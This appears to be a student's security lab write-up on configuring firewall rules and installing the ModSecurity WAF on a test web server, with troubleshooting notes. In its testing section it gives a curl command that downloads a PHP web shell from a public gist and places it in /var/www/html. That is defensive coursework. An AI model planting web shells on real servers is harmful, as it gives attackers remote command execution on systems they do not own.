# Purpose
In this lab, we augmented our Web01 VMs by adding a web application firewall (WAF) and tested its performance by running malicious HTTP requests against the Wazuh agent.
***
# Additional FW01 Configurations
On FW01, add a new rule to the WAN-to-DMZ firewall to allow established connections back through.

```
configure
set firewall name WAN-to-DMZ rule 1 action 'accept'
set firewall name WAN-to-DMZ rule 1 state established 'enable'
```

Then, add a new rule to the DMZ-to-WAN firewall for dealing with software updates.

```
set firewall name DMZ-to-WAN rule 999 action 'accept'
set firewall name DMZ-to-WAN rule 999 source address '172.16.50.3'
commit
save
```
***
# Mod Security Installation
On Web01, install Mod Security.

```
sudo yum install mod_security mod_security_crs php php-common php-opcache php-cli php-gd php-curl php-mysqlnd -y
```

When the installation completes, remove rule 999 created on FW01.

```
configure
set firewall name DMZ-to-WAN rule 999 disable
commit
save
```

Restart Apache: ```systemctl restart httpd```

Then run the following commands to verify that Mod Security was loaded.

![image](https://github.com/user-attachments/assets/16d1d7a5-af9c-41e6-856d-5a24a467e4f7)

![image](https://github.com/user-attachments/assets/ea9dad24-008f-4352-8cc4-b74cfa9d51f3)
***
# Testing Mod Security
On RW01, use the ```curl``` command to access Web01 by its IP address.

![image](https://github.com/user-attachments/assets/4f74ec5e-dd9b-4b19-b8c2-84c8ad17a575)

On Web01, download and save the following PHP web shell from https://gist.githubusercontent.com/joswr1ght/22f40787de19d80d110b37fb79ac3985/raw/c871f130a12e97090a08d0ab855c1b7a93ef1150/easy-simple-php-webshell.php to a .php file on Web01.

```
sudo curl -so - "https://gist.githubusercontent.com/joswr1ght/22f40787de19d80d110b37fb79ac3985/raw/c871f130a12e97090a08d0ab855c1b7a93ef1150/easy-simple-php-webshell.php" > shell.php
```

Move the file to the **/var/www/html** directory and verify that the contents have been saved to the file.

```sudo mv shell.php /var/www/html```

![image](https://github.com/user-attachments/assets/0bb8bfb8-58ff-4de7-b277-a12bf17370aa)

[Resume on deliverable 3]

***
# Troubleshooting
## Unable to install **curl** on RW01
I was unable to use the ```curl``` command to access Web01 from RW01. This issue was because I did not have **curl** installed, but I was also not able to update my packages since my repository keys were expired. To fix this error, I ran the following command.

```
sudo wget -qO - https://dl.google.com/linux/linux_signing_key.pub | sudo tee /etc/apt/trusted.gpg.d/google.asc >/dev/null
```

Then I ran ```sudo apt update``` and ```sudo apt-get install curl```. I was now able to update the packages and install **curl**.

## Unable to obtain web contents on Web01
I was also unable to obtain web contents on Web01. This issue was because disabling rule 999 on FW01 blocked out outside traffic to Web01. In order to fix this issue, I re-enabled rule 999 on FW01 using the following commands.

```
configure
delete firewall name DMZ-to-WAN rule 999 disable
commit
save
```

Re-enabling this rule allowed me to ping google.com and access outside of the network on Web01.